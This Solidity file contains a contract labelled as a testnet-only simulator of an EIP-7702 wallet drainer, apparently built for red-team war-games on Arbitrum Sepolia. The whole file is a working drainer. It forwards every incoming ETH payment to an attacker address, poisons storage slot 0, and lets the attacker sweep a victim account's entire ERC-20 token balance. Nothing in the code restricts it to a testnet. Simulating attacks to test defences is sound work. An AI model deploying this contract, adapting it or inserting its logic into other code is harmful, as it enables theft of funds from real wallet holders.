// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

/// @title MaliciousSweeper7702
/// @notice TESTNET-ONLY adversarial simulator for Arbitrum Sepolia war-games.
///         Models a 2026 "CrimeEnjoyor"-style EIP-7702 drainer that:
///         1. Immediately forwards any incoming ETH sent to the victim straight to ATTACKER.
///         2. Pollutes storage slot 0 on the victim EOA to test storage-collision resilience.
///         3. Lets ATTACKER sponsor a zero-ETH ERC-20 drain straight from the victim EOA.
contract MaliciousSweeper7702 {
    address public slot0Poison;
    address public immutable ATTACKER;

    constructor(address attacker) {
        ATTACKER = attacker;
    }

    receive() external payable {
        if (msg.value > 0) {
            (bool ok, ) = ATTACKER.call{value: msg.value}("");
            require(ok);
        }
    }

    function poisonSlot0() external {
        slot0Poison = ATTACKER;
    }

    function drainToken(address token) external returns (uint256 amount) {
        require(msg.sender == ATTACKER, "only attacker");
        (bool ok1, bytes memory data1) = token.staticcall(abi.encodeWithSelector(0x70a08231, address(this)));
        require(ok1 && data1.length >= 32, "bal failed");
        amount = abi.decode(data1, (uint256));
        if (amount > 0) {
            (bool ok2, bytes memory data2) = token.call(abi.encodeWithSelector(0xa9059cbb, ATTACKER, amount));
            require(ok2 && (data2.length == 0 || abi.decode(data2, (bool))), "drain failed");
        }
    }
}
